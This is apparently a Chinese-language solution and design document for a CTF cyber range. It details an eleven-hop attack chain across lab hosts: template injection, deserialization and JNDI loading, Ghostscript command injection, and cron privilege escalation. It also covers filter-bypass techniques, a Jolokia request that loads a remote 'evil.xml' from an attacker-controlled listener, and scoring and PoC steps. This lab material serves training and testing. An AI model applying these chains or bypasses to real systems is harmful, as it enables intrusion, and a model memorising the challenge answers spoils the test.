# range-ali-ctf-005 — 攻击路径与解法

本文档描述完整攻击链、使其可黑盒解出的线索链、请求过滤规则及其绕过类别，以及如何运行
和验证随附的 PoC。内容保持在机制层面——漏洞类别、跳转逻辑、哪个产物解锁哪一步——
而不是一份可以直接复制粘贴的攻击脚本。可运行的利用代码本身位于 `scripts/attacker/`，
见下文“运行 PoC”一节。

## 链路总览

```
external --(edge-1)--> dmz-gateway                 [入口 A]
external --(edge-5)--> host9                       [入口 B，独立]

入口 A 或入口 B --(edge-2)--> host8                [yarn]
host8 --(edge-3)--> host1                          [redis shell，过程]

  host1 --(edge-8)--> host2 --(edge-9)--> host3
        --(edge-10)--> host4 --(edge-11)--> host6  [分支 1 终点]

  host1 --(edge-4，本地 root)--> host1 root
        --(net-b2 / wg-data)--> host5 --(edge-7)--> host7
                                                   [分支 2 终点]
```

靶场有两个计分终点：`host6`（Flask/Ghostscript 图像转换主机）上的用户级 Shell，
marker 为 `/tmp/user_marker`；以及 `host7`（Solr 主机）上的用户级 Shell，marker 也是
`/tmp/user_marker`。`host1` 上另有全链唯一的 root marker，位于
`/root/root_marker`。`host1` 的 Redis shell 只是过程，不计分。

设计说明：这条链路里每一个自定义凭据、令牌或路由都只有唯一一个可发现的来源，且该来源
只有在拿下上一跳之后才可读取。入口 A 从门户自身暴露的备份起步；入口 B 从字典扫描命中的
弱管理员口令起步。没有任何东西可以在游戏外猜到，两条分支终点不同、不汇聚。

## 攻击链逐边说明

| 边 | 跳转 | 机制 | 获得身份 |
|---|---|---|---|
| edge-1 | external → dmz-gateway | ThinkCMF 模板 fetch，前置真实管理员会话与会话绑定 CSRF token；W1 字面量过滤用变量函数绕过 | `www-data` |
| edge-2 | dmz-gateway 或 host9 → host8 | YARN ResourceManager 前置 CI runner Bearer 校验；作业提交到队列 `ops-maintenance` | `yarn`（非 root） |
| edge-3 | host8 → host1 | 从门户备份或 host9 的 ACL 文件取得 Redis ACL 口令；streamNACK 堆破坏 RCE | `redis`（过程，不计分） |
| edge-4 | host1 → host1（本地） | root cron source 缓存账户可写的维护环境文件；root 随后读取 WireGuard 私钥并拉起 `wg-data` | `root` |
| edge-5 | external DMZ → host9 | 字典扫描命中 DataEase 管理员弱口令；JDBC 驱动覆盖触达 H2 `INIT` 钩子 | `dataease` |
| edge-6 | host1 root → host5 | 只能经 `net-b2` 与 `wg-data` 隧道到达；broker 交接凭据加 Jolokia `addNetworkConnector` 加载 `xbean` Spring XML | `activemq` |
| edge-7 | host5 → host7 | host5 的 0600 env 提供 Solr Basic 凭据；Config API 启用 Velocity；W4 字面量过滤用 JSON Unicode 与百分号编码参数名绕过 | `solr`（分支 2 终点） |
| edge-8 | host1 → host2 | 从 `druid-connector` 的 JVM heap 提取 Druid Basic 凭据；host1 本地目录服务与类文件 HTTP；W3 字面量过滤用 JSON Unicode 绕过 | `druid` |
| edge-9 | host2 → host3 | 交接 tar 内含 sunny/sammy 的 ed25519 私钥与用户证书；sshd 只信任用户 CA | `sammy` |
| edge-10 | host3 → host4 | host3 交接文件提供 XXL-JOB 访问令牌；Hessian2 载荷触达 JNDI `BeanFactory`/RMI 引用 | `xxljob` |
| edge-11 | host4 → host6 | 用 host4 的 0600 私钥签发 RS256 JWT；Flask 上传被 Ghostscript 9.21 按 EPS 解析；W2 字面量过滤用 PostScript 八进制转义绕过 | `flask`（分支 1 终点） |

### edge-1：external → dmz-gateway

公开内容门户（ThinkCMF X2.2.3）通过 `robots.txt` 暴露备份目录：
`/data/backup/` 是 `/var/backups/portal` 的 Apache 别名。目录中有两个有用文件：

- `admin-2026.env`（0640，`root:www-data`）：当次部署的管理员凭据
  （`ADMIN_USER` / `ADMIN_PASSWORD`）；
- `thinkcmf-20261022.sql.gz`（0640，`root:ops`）：门户数据库 dump，内含
  `redis_pass` 选项。

攻击者用真实管理员账号登录，取得 `PHPSESSID`。登录后的后台页面会暴露会话绑定的
`<meta name="csrf-token">` 值。直接请求模板 `fetch`/`display` 动作时，服务端要求
真实管理员会话（`user_type=1`、`user_status=1`）且请求携带匹配的 CSRF token。随后
W1 检查提交的模板内容中是否出现字面量 `<php`、`eval(`、`system(`、
`file_put_contents(`、`assert(`。

绕过方式是不写出这些字面量：载荷用字符串拼接构造 `file_put_contents`
（`'file_put'.'_contents'`），再通过变量函数调用；PHP Shell 本体以 base64 存放。
写入成功后 `cmd.php` 落在 Web 目录，执行确认 `www-data`（uid 33），并写入用户 marker。

UEditor 上传是侧门而非主入口：现在要求已验证会员会话
（`member_authenticated`、`user_status=1`、`user_type=2`、
`member_verified=1`），自助注册已关闭并返回 403。

### edge-2：dmz-gateway 或 host9 → host8

`host8` 上的 Hadoop YARN ResourceManager 只监听回环；面向 net1 的 `8088` 是前置
代理，要求 `Authorization: Bearer <token>`。令牌是同一份部署期 CI runner secret，
同时挂载到两个入口服务：

- `dmz-gateway`：`/opt/ci/runner/config.toml`（0640 `ci:www-data`），edge-1 后可读；
- `host9`：`/opt/dataease/conf/ci-runner.toml`（0600 `dataease`），edge-5 后可读。

代理把通过校验的请求转发给以非特权 `yarn` 用户（uid 1500）运行的 ResourceManager；
ApplicationMaster 的命令同样以 `yarn` 执行，这台主机不提供 root。门户运维目录
（`/opt/portal/ops/bigdata-queue.md`）指明唯一接受提交的队列 `ops-maintenance`；
产品默认队列已下线。

提交的作业写入 `/tmp/user_marker`，在 `18080` 启动 bundle 服务、在 `29000` 启动 TCP
relay，并保持存活。这个 pivot 是下一跳的前提，因为 `host1:6379` 只接受 `host8` 源地址。

### edge-3：host8 → host1

`host1` 的 Redis 缓存使用 ACL 文件（`/etc/redis/users.acl`，0640 `root:redis`）。
ACL 口令出现在两个只有拿下前序主机后才能读取的位置：

- edge-1 取得门户 dump 中的 `redis_pass`；
- host9 的 `/opt/dataease/conf/redis.acl`（0600 `dataease`），供入口 B 使用。

`host1` 安装 iptables 规则，`6379/tcp` 只接受回环与 `host8` 源地址，其余来源 DROP。
因此攻击者必须经 host8 pivot 连接。

通过认证后，目标 Redis 7.4.8 存在真实的堆破坏原语：通过构造 stream NACK 与快照恢复
操作，成功时劫持内部函数指针，以 `redis` 身份执行命令。该利用是概率性的，随附 PoC 最多
重试 48 次，因此第一次失败是预期行为。

这个 Shell 是过程而非计分点，它提供 `host1` 的 net1/net2 位置，从而开启分支 1。

### edge-4：host1 本地提权与分支 2 能力门

root 属主的维护脚本 `/opt/host1-cache/ops/maintenance.sh` 由 root crontab 每分钟
执行，开头即：

```sh
. /var/lib/host1-cache/maintenance.env
```

该环境文件属主 `root:redis`、权限 `0664`。`redis` 账户可向其追加命令；下一次计划任务
触发时 root Shell 会 source 该文件并执行。载荷以 uid 0 写入 `/root/root_marker`，
这是全靶场唯一的 root marker，也是 `host1` 唯一的计分点。PoC 把 marker 命令与
`wg-quick up wg-data` 追加到同一文件，因此 root cron 在同一个周期内完成提权并拉起
隧道。

root 同时是分支 2 的能力门。`/root/wg/host1.key`（0600）与
`/etc/wireguard/wg-data.conf`（0600）只有 root 可读；配置分配 10.99.0.1/24，
peer 为 `host5-b2:51820`。root 执行：

```sh
wg-quick up wg-data
```

之后 `net-b2` 底层网段才可用。普通 `redis` Shell 读不到私钥，也没有 `NET_ADMIN`，
`wg-quick up` 与 `ip link add wg-data type wireguard` 都会失败；即使知道全部秘密也
无法绕过 root 门。host5 侧的 net-b2 ACL 只接受来自 host1 underlay 地址的 UDP 51820，
其余全部 DROP，因此 redis Shell 直接 `curl http://host5:8161/` 会超时。

### edge-5：external DMZ → host9（入口 B）

DataEase CE 2.10.10 报表平台监听 `host9:8100`，可从 DMZ 直接访问。管理员口令被重置为
“产品名+年份”形式的弱口令（如 `Dataease@2024`），登录接口无锁定与限速，短字典扫描即可
命中。

登录后，攻击者向 `/de2api/datasource/validate` 提交 base64 编码的 JSON 配置。声明
`type=oracle` 会走一条不套用 H2 `INIT`/`RUNSCRIPT` 黑名单的代码路径；随后把驱动覆盖为
`org.h2.Driver`，并给出：

```
jdbc:h2:mem:lf_report;...;INIT=CREATE ALIAS ...;CALL ...
```

H2 编译内联 Java 并执行 `Runtime.exec`，以 `dataease`（uid 998）运行命令并写入用户
marker。该入口不依赖 `host1`：不需要 host1 Shell、不需要 host1 本地凭据文件，也不经过
Redis 会话。

### edge-6：host1 root → host5

这一跳只有在 edge-4 完成后才存在。`wg-data` 拉起后，`10.99.0.5:8161` 才能经隧道
访问；在此之前，host5 的 net-b2 ACL 会静默丢弃数据包。ActiveMQ 管理员凭据在 host1 的
交接文件 `/var/backups/host1-cache/broker-access-2026.env`（0640 `root:redis`）中，
root 可读。

攻击者从 host1 的 18080 监听提供恶意 Spring XML（`evil.xml`），并调用 broker 的
Jolokia：

```
POST http://10.99.0.5:8161/api/jolokia/
operation: addNetworkConnector(java.lang.String)
argument:  static:(vm://rcebroker42?brokerConfig=xbean:http://10.99.0.1:18080/evil.xml)
```

broker 加载该 XML，其中带 `init-method="start"` 的 `java.lang.ProcessBuilder`
bean 以 `activemq`（uid 999）启动 Shell。命令从 `10.99.0.1:18080` 取回 stage bundle
并执行 `boot.sh h5 10.99.0.1`，写入用户 marker。

### edge-7：host5 → host7（分支 2 终点）

`host7:8983` 上的 Solr 8.2.0 位于本地 Nginx 代理之后，要求 Basic 认证。凭据在 host5
的 `/home/activemq/ops/solr-access-2026.env`（0600 `activemq`）中，edge-6 取得的
Shell 可读。

Nginx 前置的 W4 拦截请求行或请求体中的字面量 `update-queryresponsewriter` 与
`v.template.custom`。攻击者：

1. POST `/solr/lf-docs-prod/config`，请求体 JSON 的键写成
   `update-queryresponsewriter`，启用 `VelocityResponseWriter` 与 params
   resource loader；
2. 请求 `/solr/lf-docs-prod/select`，带 `wt=velocity`、`v.template=custom`，
   执行参数写作 `v.template%2ecustom=...`。

百分号编码的参数名不匹配过滤器的字面量，但 Solr 会正常解码。Velocity 模板调用
`Runtime.getRuntime().exec`，命令以 `solr`（uid 8983）执行并写入用户 marker。这是
分支 2 的终点，不再通向 `host6`。

### edge-8：host1 → host2

Druid 25.0.0 前置 Basic 认证代理监听 `host2:8888`。管理员凭据不在攻击者可直接读取的
文件里：host1 上的 `druid-connector` 进程以 `redis` uid 运行，启动时读取一份 0400
的 secret 副本，把 `Authorization: Basic ...` 值装入 JVM heap 后 unlink 文件。由于
connector 与攻击者 Shell 同 uid，攻击者可以 dump heap：

```sh
jcmd <pid> GC.heap_dump /tmp/druid.hprof
strings /tmp/druid.hprof
strings -el /tmp/druid.hprof    # JDK 8 字符串为 UTF-16LE
```

从中恢复 `Basic` 头（`user:password` 的 base64）。

随后滥用 Druid supervisor API 进行 JNDI 类加载。承载环境完全在 host1 本地：

- `/opt/ops/jndi_server.py` 以 `--mode druid --codebase http://host1:8000/` 监听 1389；
- `python3 -m http.server 8000 --directory /srv/dirsvc/www` 从 `redis` 可写目录
  提供 `Exploit.class`。

supervisor 名是 host1 缓存中播种的非秘密值。向
`/druid/indexer/v1/supervisor?id=lf-ingest-prod` POST 时携带 Basic 头，Kafka 摄取
spec 的 `sasl.jaas.config` 使用 `JndiLoginModule`，并设置
`user.provider.url="ldap://host1:1389/o=druid"`。W3 拦截字面量 `jndiloginmodule`
与 `ldap://`；载荷用 JSON Unicode 转义（`JndiLoginModule`、
`ldap:...`）写出，JSON 解析器在过滤器检查原始请求体之后才解码。

Druid 按引用从 `http://host1:8000/Exploit.class` 加载类，静态初始化块以 `druid`
（uid 1200）执行。全程不需要外网或攻击者侧回调。

### edge-9：host2 → host3

`host2` 上有 `/var/backups/host3-access-2026.tar.gz`（0640 `root:ops`）。`druid`
账户属于 `ops` 组，因此 edge-8 的 Shell 可读。压缩包包含：

- `host3-access.txt`（交接说明）；
- `sunny_ed25519` 与 `sunny_ed25519-cert.pub`；
- `sammy_ed25519` 与 `sammy_ed25519-cert.pub`。

堡垒机 sshd 监听 `22022`，`PasswordAuthentication no`，仅信任
`TrustedUserCAKeys /etc/ssh/user_ca.pub`，账号口令锁定。登录需要私钥加部署期用户 CA
签发的证书。攻击者先用 `sunny` 验证密钥/证书对，再以 `sammy`（uid 1001，`ops` 组）
登录，写入用户 marker 并启动 host3 pivot。路径只使用该压缩包中的私钥与用户证书。

### edge-10：host3 → host4

`host3` 上有 `/var/backups/xxljob-access-2026.txt`（0640 `root:ops`）；`sammy`
属于 `ops` 组，可读。文件包含调度器 `/api` 使用的 `XXL-JOB-ACCESS-TOKEN`。

xxl-job-admin 2.0.2 在反序列化 Hessian2 请求体之前校验该请求头。控制台
（`/toLogin`、`/login`、`/jobgroup`、`/jobinfo`、`/jobcode`、`/joblog` 及静态
后台资源）仅允许本机回环，控制台口令不在任何交接材料中；跨网段只能到 `/api`。

载荷是 Hessian2 对象图，其 JNDI 引用指向 `rmi://host3:1390/o=xxl`。host3 的反向
转发器把 RMI 注册表/对象查询沿 host2 → host1 → dmz 送到攻击者响应端。响应端返回
Tomcat `ResourceRef`（`javax.el.ELProcessor`，`BeanFactory`，
`forceString=x=eval`），调度器解析并以 `xxljob`（uid 999）执行 EL 命令，写入用户
marker 并启动 host4 pivot。

### edge-11：host4 → host6（分支 1 终点）

调度器持有 RS256 签名私钥 `/opt/xxl-job/conf/jwt-signing.pem`（0600 `xxljob`）。
host6 的图像转换服务只持公钥，自行验签（算法 `RS256`、issuer `xxl-job`、
audience `imgconvert`、要求 `exp`、5 秒 leeway）。不存在静态作业令牌：攻击者用
host4 的私钥现场签发短 TTL JWT（PoC 使用 120 秒），放在上传请求的 `X-Job-Token` 头中。

上传文件名是 `.png`，但内容以 `%!PS-Adobe-3.0 EPSF-3.0` 开头，Pillow 会按真实
格式识别并调用 Ghostscript 9.21 渲染。W2 读取上传字节、转小写后拦截字面量 `%pipe%`
与 `currentdevice putdeviceprops`。绕过方式是用 PostScript 八进制转义表示百分号
（`\045pipe\045`），并在 `currentdevice` 与 `putdeviceprops` 之间插入换行；
Ghostscript 解析器会重组 token，而过滤器的字面量匹配看不到它们。经典输出设备命令注入
以 `flask`（uid 1000）执行 Shell 并写入用户 marker。这是分支 1 的终点，不再通向
`host7`。

## 请求过滤规则与绕过类别

| 位置 | 拦截内容 | 绕过类别 |
|---|---|---|
| `dmz-gateway`，模板 fetch 动作 | 字面量 `<php`、`eval(`、`system(`、`file_put_contents(`、`assert(`（不区分大小写） | 用变量函数与字符串拼接实现同样逻辑，Shell 本体以 base64 存放 |
| `host2`（Druid），supervisor 提交 | 请求行、查询串或请求体中的字面量 `jndiloginmodule` 与 `ldap://` | JSON Unicode 转义，在原始请求体检查之后才解码 |
| `host7`（Solr），config 与 select 请求 | 请求行或请求体中的字面量 `update-queryresponsewriter` 与 `v.template.custom` | config 键用 JSON Unicode 转义；查询参数名用百分号编码 |
| `host6`（Flask/Ghostscript），上传文件 | 转小写后字节中的字面量 `%pipe%` 与 `currentdevice putdeviceprops` | PostScript 八进制转义与分词空白/换行 |

每道过滤规则的作用范围都严格限定在各自的那一个接口上，不影响其他路由上的正常流量与
健康检查。

## 线索链

这条链路里的每一个自定义元素都只通过玩家**已经**拿下的某台主机上的一条记录、缓存条目或
配置产物披露——从不会在拿下之前就可见，也不存在通往同一产物的第二条更容易的路径。

- 入口 A：`robots.txt` → `/data/backup/` → 管理员凭据 env 与含 `redis_pass` 的
  SQL dump。门户运维目录指明 YARN 队列 `ops-maintenance`。
- 入口 A/B：`dmz-gateway` 或 `host9` 上的 CI runner 配置携带 host8 前置代理的
  Bearer 令牌。
- `host1`：门户 dump 或 host9 的 ACL 文件携带 Redis 口令；
  `/var/lib/host1-cache/maintenance.env` 是 root 提权原语；
  `/root/wg/host1.key` 是 root-only 的分支 2 门；
  `/var/backups/host1-cache/broker-access-2026.env` 携带 ActiveMQ 凭据；
  `druid-connector` 的 heap 携带 Druid Basic 头；`/opt/ops/jndi_server.py` 与
  运维 README 描述本地目录服务。
- `host2`：`/var/backups/host3-access-2026.tar.gz` 携带 host3 的 SSH 私钥与
  用户证书。
- `host3`：`/var/backups/xxljob-access-2026.txt` 携带 xxl-job 访问令牌。
- `host4`：`/opt/xxl-job/conf/jwt-signing.pem` 用于签发 host6 的 JWT；host6
  只持公钥。
- `host5`：`/home/activemq/ops/solr-access-2026.env` 携带 Solr Basic 凭据。
- `host9` 入口 B：弱管理员口令由字典扫描发现，而不是从其他主机读取。

`host1` 由于是全链分叉点，且同时位于 net1、net2 与 net-b2，积累了多个下游服务的
凭据。

## Marker / 计分对照表

校验器用 `stat -c %u` 检查 marker 属主 UID；用户名只用于展示。

| 阶段 id（`challenge.json`） | 边 | 主机 | 身份 | UID | 权重 | Marker 路径 |
|---|---|---|---|---|---:|---|
| `edge1_dmz_gateway_user` | edge-1 | `dmz-gateway` | `www-data` | 33 | 1 | `/tmp/user_marker` |
| `edge2_host8_user` | edge-2 | `host8` | `yarn` | 1500 | 1 | `/tmp/user_marker` |
| `edge4_host1_root` | edge-4 | `host1` | `root` | 0 | 2 | `/root/root_marker` |
| `edge5_host9_user` | edge-5 | `host9` | `dataease` | 998 | 1 | `/tmp/user_marker` |
| `edge6_host5_user` | edge-6 | `host5` | `activemq` | 999 | 3 | `/tmp/user_marker` |
| `edge7_host7_user` | edge-7 | `host7` | `solr` | 8983 | 3 | `/tmp/user_marker` |
| `edge8_host2_user` | edge-8 | `host2` | `druid` | 1200 | 1 | `/tmp/user_marker` |
| `edge9_host3_user` | edge-9 | `host3` | `sammy` | 1001 | 1 | `/tmp/user_marker` |
| `edge10_host4_user` | edge-10 | `host4` | `xxljob` | 999 | 2 | `/tmp/user_marker` |
| `edge11_host6_user` | edge-11 | `host6` | `flask` | 1000 | 2 | `/tmp/user_marker` |

权重采用 1/2/3 制，合计 17。下面的计分条目按阶段数描述，括号内为加权分。

共 10 个计分服务：9 个用户 marker 加 `host1` 的唯一 root marker。`host1` 的 `redis`
Shell 不是阶段。15 台诱饵主机（`host10`…`host24`）完全不带 marker；正确的一轮攻击从
不需要触碰它们。

按分支计分：

- 不提权路径最多可拿 7 个阶段（加权 9；只走一个 DMZ 入口时为 8）：入口 A
  （`dmz-gateway`）、入口 B（`host9`）、`host8`、`host2`、`host3`、`host4`、
  `host6`。
- `host1` root 再加 3 个阶段（加权 8）：`host1`（2）、`host5`（3）、
  `host7`（3）。
- 单个 DMZ 入口 + 完整提权分支的加权总分为 16；两个入口都走时再加第二个
  入口的 1 分，合计 17。
- 两条分支终点不同（`host6` 与 `host7`）；任一条分支都不需要另一条的终点。

## 运行 PoC

靶场在 `scripts/` 下提供了一套完整可运行的端到端利用：

```bash
# 1. 构建 25 台主机镜像与攻击者镜像。
scripts/build.sh

# 2. 重建干净基线。清除上一轮的 marker、Web Shell、任何类似 cron 的追加内容
#    以及调试进程。
scripts/reset.sh

# 3. 对照干净基线做只读校验。预期 0/10，且退出码非零——这是预期的干净初始状态。
WAIT_SECS=0 scripts/verify.sh

# 4. 从 dmz 入口出发执行真实攻击链，然后校验。
#    预期成功时退出码为 0（10/10）。
scripts/poc.sh
scripts/verify.sh
```

`scripts/verify.sh` 从 `challenge.json` 读取 marker 列表与期望 UID，只在目标容器内
读取 marker 文件，从不写入 marker，从不用 `docker exec`/`docker cp` 抄近路，也不
触碰诱饵。这与自动化评测打分器所做的只读检查完全一致，因此本地 `verify.sh` 跑出
10/10 可以可靠地预测计分结果。

以下两个时序行为是预期行为，不是缺陷：

- Redis 堆利用（edge-3）是概率性的，内部会自动重试；实测中从第一次尝试到两位数次
  尝试才成功的情况都出现过。
- 消费 `maintenance.env` 的 root cron 每分钟触发一次，因此 PoC 会刻意等待至少一个
  周期再校验。

攻击者自身的一次性容器使用固定的专属主机名，而不是 Compose 默认的服务别名，目的正是
避免重新运行 PoC 时与上一轮遗留的调试容器发生冲突。

已知构建环境限制：`host16` 诱饵镜像在构建期从 GitHub 下载 MinIO server、`mc` 与上游
entrypoint 脚本。在网络较慢、经代理或有限流的沙箱中，这个诱饵镜像可能构建很慢甚至
超时。这是诱饵构建的环境限制，不是攻击链问题：`host16` 不在任何计分路径上，10 台计分
主机与 PoC 都不依赖它。如果沙箱无法完成该镜像，可以不带 `host16` 启动计分服务并继续；
完整 10/10 不需要诱饵全部健康。

实际的利用实现（逐跳的转发/中继链路、为反序列化和远程类加载类跳生成的 payload、
用于 JNDI 式跳转的目录服务模拟响应等）位于 `scripts/attacker/`——`attack.py` 是主
驱动脚本，`jndi_server.py` 是 Druid 那一跳使用的目录服务模拟响应程序，
`scripts/attacker/java/` 与 `scripts/attacker/stage/` 子目录下是编译好的 payload
生成器与各跳的启动脚本。如需字面量级别的请求细节，请直接阅读这些文件；本文档刻意只停留
在机制层面。